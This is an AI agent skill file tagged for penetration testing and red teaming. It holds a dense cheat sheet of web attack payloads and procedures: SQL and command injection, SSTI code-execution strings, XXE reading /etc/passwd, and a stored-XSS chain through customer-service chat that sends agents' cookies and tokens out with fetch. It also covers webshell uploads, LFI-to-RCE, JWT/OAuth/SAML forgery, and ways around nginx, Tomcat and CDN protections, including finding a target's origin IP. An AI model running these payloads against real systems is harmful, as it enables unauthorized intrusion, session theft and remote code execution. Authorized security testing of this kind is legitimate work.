---
name: web-attack-methods
description: >-
  Full-stack web attacks: SQLi/command injection/SSTI/XSS/SSRF/NoSQL, authentication JWT/OAuth/SAML, LFI/upload, Tomcat/WS/STOMP/XFF/PATH_INFO/CDN 502/Wangsu JS challenge bypass. Use when testing Web injection, auth bypass, server-side, WAF/CDN bypass.
metadata:
  tags: [penetration-testing, red-team]
---

## Web Attack Methods (Injection / Authentication / Server-Side / Misc / CDN)

```
=== Web Injection ===
SQLi: sqlmap -u URL --technique=BEUSTQ --risk=3 --level=5 --os-shell | manual testing ' OR 1=1-- / ' AND SLEEP(5)--
  Bypass SEL/**/ECT, case variations, CHAR() | Escalate OUTFILE→webshell / xp_cmdshell / UDF
Command injection: ; | && $(cmd) `cmd` %0a | bypass space with $IFS, replace cat with tac/nl | OOB ;nslookup $(whoami).OOB
SSTI: {{7*7}}Jinja2 ${7*7}FreeMarker #{7*7}Ruby | Jinja2 {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
XSS: HTML/attribute/JS/href/DOM/SVG | bypass CSP with JSONP/AngularJS CDN | XXE: <!ENTITY xxe SYSTEM "file:///etc/passwd">/"http://OOB/"
🚨Stored XSS via WebSocket/STOMP chat: customer service systems (OCS/LiveChat) agent panels often render visitor messages with innerHTML/v-html (Vue domProps innerHTML)
  Attack chain: visitor STOMP connection→send message containing <img src=x onerror=fetch(...)>→agent opens conversation→XSS executes in agent's browser→steal cookie/token/localStorage
  Key: the agent browser usually has outbound internet access (not subject to backend air-gap restrictions)! payload targets: document.cookie + localStorage + fetch(admin API).then(exfil)
  Bypass: messages with mf:1 (visitor identity) and tp:0 (text type) have content inserted directly into innerHTML; image messages use the url field (<img src>) and don't go through innerHTML
SSRF: bypass IP 2130706433/[::1]/nip.io/#@ | cloud metadata 169.254.169.254 | Redis gopher://127.0.0.1:6379/_
NoSQL: {"password":{"$ne":""}} / {"$regex":"^a"}

=== Authentication and Authorization ===
Auth bypass: admin'-- | password reset (predictable token/Host header injection) | MFA bypass (skip/brute force 4-6 digits) | X-Forwarded-For IP rotation
IDOR: swap resource ID for horizontal privilege escalation | mass assignment {"role":"admin","isAdmin":true}
JWT: jwt_tool -X a (alg none/RS256→HS256) | -C crack weak key | kid injection | jku/x5u remote key
401/403 bypass: /admin/ /Admin /%2561dmin /admin;/ /admin..;/ | X-Original-URL/X-Rewrite-URL/X-Forwarded-For:127.0.0.1
OAuth/OIDC: redirect_uri manipulation (replacement/suffix/@ confusion/path traversal) | missing state→CSRF | PKCE downgrade | id_token apply all JWT attacks
SAML: XSW signature wrapping (SAML Raider) | signature stripping | comment truncation admin<!---->@evil | Golden SAML (IdP private key)

=== Server-Side ===
LFI: ../../../etc/passwd | php://filter read source code | data:// expect:// phar:// | RCE chain: log poisoning/session poisoning/phar deserialization
File upload: shell.php.jpg/.PHP/.php./%00 | .htaccess change parsing | GIF89a magic bytes | ImageMagick/Ghostscript
🚨Spring Boot Actuator path traversal bypasses auth interceptor: interceptor matches /api/* but actuator is whitelisted→/actuator/../api/v1/endpoint bypasses the interceptor and reaches the protected endpoint
  Principle: Spring Security/custom interceptors match paths before normalization, Tomcat routes after path normalization→path traversal bypasses the interceptor but reaches the target Servlet
  Verify: /actuator/health returns 200 (whitelist)→/actuator/../target path also returns 200 (bypass) vs direct /target returns 403/sign is empty (blocked) | /actuator/health/../../target (template path {*path} traversal)
  sign verification weakness: many custom sign checks only test whether the header is non-empty (sign:any value+expTime:any number passes)→seeing code:500 instead of "sign is empty" = verification passed | quick test: sign:0 or sign:aaa changes from "sign is empty" to 500 = only checks non-emptiness
  Escalation: after bypassing, combine with X-HTTP-Method-Override: POST to make a GET request trigger the POST handler (some Spring configurations support this)

=== Web Misc ===
🚨Tomcat ..;/ bypasses nginx path restrictions: nginx does not parse ; in URLs (treats it as part of the path), but Tomcat treats ..;/ as path traversal:
  /api/v1/v/..;/admin/path → nginx matches /api/v1/v/ (allows) → Tomcat resolves as /admin/path (traversal!)
  Verify: normal /admin returns nginx 403, using /api/v1/v/..;/admin returns Tomcat 404 = bypass succeeded
  Limitation: Spring MVC DispatcherServlet routing is independent of the filesystem; can only access static files/non-MVC paths within the same war
  Combination: pair with a JSP webshell written via Spring4Shell, or access actuator endpoints
🚨WebSocket/STOMP frames bypass nginx method restrictions: nginx returns 405 for POST /api/v1/a/login, but after WebSocket upgrade STOMP frames are unrestricted:
  1. GET /api/v1/v/ws/{3 chars}/{8 random chars}/websocket → 101 Upgrade (goes through visitor path to bypass)
  2. STOMP CONNECT → STOMP SEND destination:/app/a/login → directly reaches the Spring backend
  SockJS XHR alternative: POST .../xhr_send sends STOMP frames (204=success), no real WebSocket needed
  Pitfall: CDN disconnects quickly ("Another connection still open"); raw sockets are more stable than websocket libraries
🚨X-Forwarded-For bypasses application-layer IP blacklist: CDN trusts XFF header, application takes client IP from XFF for blacklist checks:
  Works: X-Forwarded-For: 1.1.1.1 | X-Forwarded-For: 127.0.0.1, 10.0.0.1
  Does not work: X-Real-IP, X-Client-IP, CF-Connecting-IP, True-Client-IP, Forwarded
  Detect: response contains {code:10010, msg:"blacklist"} and the data field is your real IP
🚨PATH_INFO nginx deny bypass: nginx denies .php files (returns 146B nginx 404) but PHP-FPM is still reachable via PATH_INFO:
  /denied/file.php → 404|146 (nginx blocks) | /denied/file.php/ → 16B "File not found." (PHP-FPM executes!)
  /denied/file.php/x → same as above. PHP-FPM returning "File not found." means the request penetrated nginx deny and reached PHP-FPM (only the script path is wrong)
  Exploit: if PHP is configured with cgi.fix_pathinfo=1 (default), /uploads/shell.jpg/x.php → PHP executes shell.jpg! | after confirming existence, find the FPM's actual docroot (may differ from nginx)
  Identify: nginx deny returns a fixed size (146B standard 404), PHP-FPM returns 16B "File not found." → difference in size is the breakthrough signal
🚨Response size fingerprinting (hidden file discovery): CMS catch-all routes return a fixed-size homepage (e.g. 44004B), real nginx 404 returns 146B
  File exists but is denied: returns 146B (nginx 404) | File does not exist: returns catch-all size (44004B) | → 146B = file definitely exists!
  Method: batch scan paths, classify by response size: catch-all=does not exist, nginx404=exists but blocked, other sizes=accessible
WAF bypass decision tree: encoding→protocol level→path→mutation→IP spoofing→smuggling | CORS: Origin reflection+Credentials:true
🚨CDN 502 bypass (URL pattern filtering): when CDN returns 502 for admin paths, HTTP encoding/smuggling/method changes are all useless→change protocol:
  ①WebSocket upgrade: CDNs usually only filter HTTP responses; WS paths may not be in the filter rules. /api/v1/a/ws/ returns 200 while /api/v1/a/doLogin returns 502 = WS path not filtered
  ②Find origin IP for direct connection: historical DNS/certificate transparency/SNI scanning/same-subnet scanning/email headers Return-Path/Shodan fingerprint matching/CDN origin config leaks/unique error page fingerprint→bypass CDN and connect directly to backend
  ③Non-standard ports: scan all ports on CDN nodes; some ports may proxy different backends or have different filtering rules (e.g. 8085 exposes actuator)
  ④Path traversal: /api/v1/v/..;/a/doLogin makes Tomcat route to admin while the CDN may not recognize it (note: the CDN may still filter the response)
  ⑤Wildcard DNS detection: all subdomains resolving to CDN = wildcard DNS, not real records. Compare results using 114.114.114.114/8.8.8.8
🚨WSCN/Wangsu CDN JS challenge detection and bypass: response contains `_jsc_ch_conf`+`ws_sec_page.js`=Wangsu JS challenge (not WAF block)
  Traits: cv:".domain",mt:"jhsq987",chType/chTs/chID/chHash fields | 403 page 6000+ bytes containing "Embed Iframe"
  Bypass: CDN only skips the challenge for specific whitelisted paths (e.g. /c/)→use Spring Boot ..;/ traversal (`/c/..;/target_path`) to penetrate to other backend routes
  Identify backend framework: JSON error `{"timestamp":...,"status":...,"error":...,"path":...}`=Spring Boot | 405=route exists but wrong method

=== CDN Bypass (target hidden behind CDN, admin interface returns 502) ===
CDN 502 analysis: distinguish URL pattern filtering (fixed timing ~0.3s; all methods/encodings/ports/nodes return 502) vs response content filtering vs backend down
  Key judgment: if path traversal (`/api/v1/v/..;/a/doLogin`) returns Tomcat 404 = penetrated CDN to backend; returns 502 = CDN URL pattern interception
  nginx 502 vs CDN PWS 502: nginx=edge reverse proxy down, PWS=CDN global policy
```
